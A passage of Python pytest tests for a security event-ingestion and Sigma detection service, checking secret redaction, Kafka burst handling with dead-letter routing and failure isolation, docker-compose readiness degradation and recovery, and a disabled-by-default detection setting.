            transport=httpx.ASGITransport(app=app, raise_app_exceptions=False),
            base_url="http://testserver",
        ) as ac:
            ing_resps = await asyncio.gather(
                *[ac.post("/api/v1/events/ingest", json=e) for e in envelopes]
            )
            assert all(r.status_code == 201 for r in ing_resps)

            boom_resps = await asyncio.gather(
                *[ac.get("/api/v1/_day41_secret_boom") for _ in range(5)]
            )
            for br in boom_resps:
                assert br.status_code == 500
                assert br.json() == {"message": "Internal Server Error"}
                for sec in synthetic_secrets:
                    assert sec not in br.text

            det_resps = await asyncio.gather(
                *[ac.get("/api/v1/detections/results?limit=50") for _ in range(4)]
            )
            for dr in det_resps:
                assert dr.status_code == 200
                body = dr.json()
                assert body["count"] >= 6
                for forbidden in (
                    "day41_cmd_pw",
                    "day41_cmd_apikey",
                    "day41_cmd_bearer",
                    str(DEFAULT_RULES_DIR),
                ):
                    assert forbidden not in dr.text
                # Non-sensitive diagnostic & rule metadata remain usable
                for item in body["items"]:
                    assert item["mitre_techniques"]
                    assert item["rule_metadata"]["title"]
                    assert item["explanation_data"]["rule_title"]
                    assert "raw_payload" not in item

    asyncio.run(_run_concurrent_http())

    for sec in synthetic_secrets + ("day41_cmd_pw", "day41_cmd_apikey", "day41_cmd_bearer"):
        assert sec not in caplog.text


def test_day41_kafka_concurrent_burst_dlq_offsets_and_failure_isolation(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Verify KafkaIngestionBridge under concurrent multi-message processing mixing
    Sigma-matching events, duplicates, malformed DLQ messages, and targeted detection
    persistence failures without dropping accepted events or corrupting offset commits.
    """
    mem_sess = InMemoryDetectionResultsSession()
    bundle = create_sigma_engine_bundle(config=SigmaConfig(enabled=True))
    assert bundle.pipeline_service is not None

    fail_sensor_tag = f"{_LIVE_SENSOR_PREFIX}k-det-fail"
    from app.detection.results_repository import (
        persist_detection_results_batch as real_persist_batch,
    )

    async def _targeted_det_fail(
        sess: AsyncSession, records: List[DetectionResultRecord]
    ) -> Any:
        if records and fail_sensor_tag in (records[0].explanation or ""):
            raise DetectionResultPersistenceError("Simulated Kafka stage-4 persistence failure")
        return await real_persist_batch(sess, records)

    # Trigger failure cleanly by tagging command_line which appears in explanation
    fail_cmd_marker = "day41-kafka-det-fail-cmd"

    async def _cmd_targeted_fail(
        sess: AsyncSession, records: List[DetectionResultRecord]
    ) -> Any:
        joined = json.dumps([r.matched_indicators for r in records])
        if fail_cmd_marker in joined or any(
            fail_cmd_marker in str(r.evidence) for r in records
        ):
            raise DetectionResultPersistenceError("Simulated Kafka stage-4 persistence failure")
        return await real_persist_batch(sess, records)

    monkeypatch.setattr(
        "app.detection.result_service.persist_detection_results_batch",
        _cmd_targeted_fail,
    )

    producer = RecordingKafkaProducer()
    consumer = FakeKafkaConsumer()
    bridge = KafkaIngestionBridge(
        kafka=KafkaService(producer_factory=lambda _c: producer),
        ingestion_service=IngestionService(dedup_cache=None),
        normalization_service=NormalizationService(),
        detection_hook=bundle.pipeline_service,
        session_factory=lambda: _MemoryCtx(mem_sess),
    )

    valid_envs = [
        _make_dual_match_sysmon_envelope(f"{_LIVE_SENSOR_PREFIX}k-ok", pid=4800 + i)
        for i in range(4)
    ]
    fail_det_env = _make_dual_match_sysmon_envelope(
        fail_sensor_tag, pid=4850, extra_cmd=fail_cmd_marker
    )
    benign_env = _make_benign_suricata_envelope(f"{_LIVE_SENSOR_PREFIX}k-benign", seq=1)
    malformed_json_msg = FakeKafkaMessage(topic=KafkaTopic.RAW_SYSMON.value, value=b"{not-json")
    unsupported_auditd_env = {
        "ingestion_id": str(uuid4()),
        "source_type": "auditd",
        "sensor_id": f"{_LIVE_SENSOR_PREFIX}k-auditd",
        "ingest_time": _recent_utc_iso(1),
        "raw_hash": compute_raw_hash("type=SYSCALL msg=audit(1732530000.0:1): arch=c000003e"),
        "raw_payload": "type=SYSCALL msg=audit(1732530000.0:1): arch=c000003e",
    }

    async def _run_burst() -> None:
        tasks = [
            bridge.process_message(
                FakeKafkaMessage(
                    topic=KafkaTopic.RAW_SYSMON.value,
                    value=json.dumps(env).encode("utf-8"),
                ),
                consumer=consumer,
            )
            for env in valid_envs
        ]
        # Duplicate ingestion_id replay + failing detection + benign + malformed JSON + unsupported
        tasks.extend(
            [
                bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(valid_envs[0]).encode("utf-8"),
                    ),
                    consumer=consumer,
                ),
                bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SYSMON.value,
                        value=json.dumps(fail_det_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                ),
                bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.RAW_SURICATA.value,
                        value=json.dumps(benign_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                ),
                bridge.process_message(malformed_json_msg, consumer=consumer),
                bridge.process_message(
                    FakeKafkaMessage(
                        topic=KafkaTopic.UNSUPPORTED.value,
                        value=json.dumps(unsupported_auditd_env).encode("utf-8"),
                    ),
                    consumer=consumer,
                ),
            ]
        )

        outcomes = await asyncio.gather(*tasks)
        assert all(o.committed is True for o in outcomes)
        assert len(consumer.committed_messages) == len(tasks)

        valid_outcomes = outcomes[:4]
        assert all(o.outcome in ("persisted", "duplicate_idempotent") for o in valid_outcomes)
        assert outcomes[5].outcome == "persisted"  # fail_det_env event persisted & committed safely
        assert outcomes[6].outcome == "persisted"  # benign persisted safely
        assert outcomes[7].outcome == "dlq_routed" and outcomes[7].dlq_topic == KafkaTopic.ERRORS_INGESTION.value
        assert outcomes[8].outcome == "dlq_routed" and outcomes[8].dlq_topic == KafkaTopic.UNSUPPORTED.value

        # Raw + normalized rows for fail_det_env and valid_envs + benign persisted durably
        assert any(n.ingestion_id == fail_det_env["ingestion_id"] for n in mem_sess.normalized_rows)
        for env in valid_envs:
            assert any(
                r.ingestion_id == env["ingestion_id"] for r in mem_sess.detection_result_rows
            )
        assert not any(
            r.ingestion_id == fail_det_env["ingestion_id"] for r in mem_sess.detection_result_rows
        )

    asyncio.run(_run_burst())


class _MemoryCtx:
    def __init__(self, session: InMemoryDetectionResultsSession) -> None:
        self._session = session

    async def __aenter__(self) -> InMemoryDetectionResultsSession:
        return self._session

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> bool:
        return False


def test_day41_docker_compose_audit_dependency_degradation_and_recovery(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Audit `docker-compose.yml` service config, verify `/ready` reports 503 degraded cleanly
    when one dependency (Redis) is unavailable while `/ingest` stays fail-open, and verify
    full readiness recovery when the dependency returns healthy.
    """
    compose_data = yaml.safe_load(_COMPOSE_PATH.read_text(encoding="utf-8"))
    services = compose_data["services"]
    assert set(services.keys()) == {"postgres", "redis", "qdrant", "zookeeper", "kafka"}

    for svc_name, svc_cfg in services.items():
        assert svc_cfg.get("restart") == "unless-stopped", f"{svc_name} missing restart policy"
        assert "healthcheck" in svc_cfg, f"{svc_name} missing healthcheck"

    assert services["kafka"]["depends_on"]["zookeeper"]["condition"] == "service_healthy"
    assert services["postgres"]["environment"]["POSTGRES_USER"] == settings.POSTGRES_USER
    assert services["postgres"]["environment"]["POSTGRES_DB"] == settings.POSTGRES_DB
    assert "5432:5432" in services["postgres"]["ports"]
    assert "6379:6379" in services["redis"]["ports"]
    assert "6333:6333" in services["qdrant"]["ports"]
    assert "2181:2181" in services["zookeeper"]["ports"]
    assert "9092:9092" in services["kafka"]["ports"]
    assert f"PLAINTEXT_HOST://{settings.KAFKA_BROKERS}" in services["kafka"]["environment"][
        "KAFKA_ADVERTISED_LISTENERS"
    ]

    # Verify /ready degraded 503 -> fail-open /ingest -> recovery 200 OK cleanly
    async def _ok_true(*args: Any, **kwargs: Any) -> bool:
        return True

    async def _fail_redis(*args: Any, **kwargs: Any) -> bool:
        return False

    monkeypatch.setattr("app.api.health.check_db_health", _ok_true)
    monkeypatch.setattr("app.api.health.qdrant_service.check_health", _ok_true)
    monkeypatch.setattr("app.api.health.kafka_service.check_health", _ok_true)
    monkeypatch.setattr("app.api.health.redis_service.check_health", _fail_redis)

    mem_sess = InMemoryDetectionResultsSession()
    app = create_app()

    async def _override_db():
        yield mem_sess

    app.dependency_overrides[get_db] = _override_db
    client = TestClient(app, raise_server_exceptions=False)

    r_health = client.get("/health")
    assert r_health.status_code == 200
    assert r_health.json()["status"] == "ok"

    r_degraded = client.get("/ready")
    assert r_degraded.status_code == 503
    detail = r_degraded.json()["detail"]
    assert detail["status"] == "degraded"
    assert detail["redis"] is False
    assert detail["postgres"] is True
    assert detail["qdrant"] is True
    assert detail["kafka"] is True

    # HTTP /ingest still operates fail-open when Redis cache is unavailable
    with monkeypatch.context() as mp:
        async def _redis_boom(*args: Any, **kwargs: Any) -> Any:
            raise ConnectionError("Redis unavailable")

        from app.api.v1.endpoints.events import _default_ingestion_service

        if _default_ingestion_service._dedup_cache is not None:
            mp.setattr(
                _default_ingestion_service._dedup_cache,
                "check_and_record_dedup",
                _redis_boom,
            )
        r_ing = client.post(
            "/api/v1/events/ingest",
            json=_make_benign_suricata_envelope(f"{_LIVE_SENSOR_PREFIX}failopen", seq=1),
        )
        assert r_ing.status_code == 201
        assert len(mem_sess.raw_rows) == 1

    # Dependency recovery restores /ready 200 OK
    monkeypatch.setattr("app.api.health.redis_service.check_health", _ok_true)
    r_recovered = client.get("/ready")
    assert r_recovered.status_code == 200
    assert r_recovered.json() == {
        "status": "ok",
        "postgres": True,
        "redis": True,
        "qdrant": True,
        "kafka": True,
    }


def test_day41_runtime_disabled_by_default_safety_invariant() -> None:
    """Confirm SIGMA_DETECTION_ENABLED remains False by default with hooks inactive."""
    assert settings.SIGMA_DETECTION_ENABLED is False
    assert Settings(_env_file=None).SIGMA_DETECTION_ENABLED is False
    assert resolve_safe_runtime_detection_hook(Settings(_env_file=None)) is None
    assert kafka_ingestion_bridge._detection_hook is None

    client = TestClient(create_app())
    st = client.get("/api/v1/detections/rules/sigma/status")
    assert st.status_code == 200
    body = st.json()
    assert body["runtime_enabled"] is False
    assert body["status"] == "disabled"
    assert body["http_ingestion_hook_active"] is False
    assert body["kafka_ingestion_hook_active"] is False
    expected_rules = load_sigma_rules_from_directory(DEFAULT_RULES_DIR)
    assert expected_rules.issue_count == 0
    assert body["loaded_rules_count"] >= 40
    assert body["loaded_rules_count"] == expected_rules.loaded_count
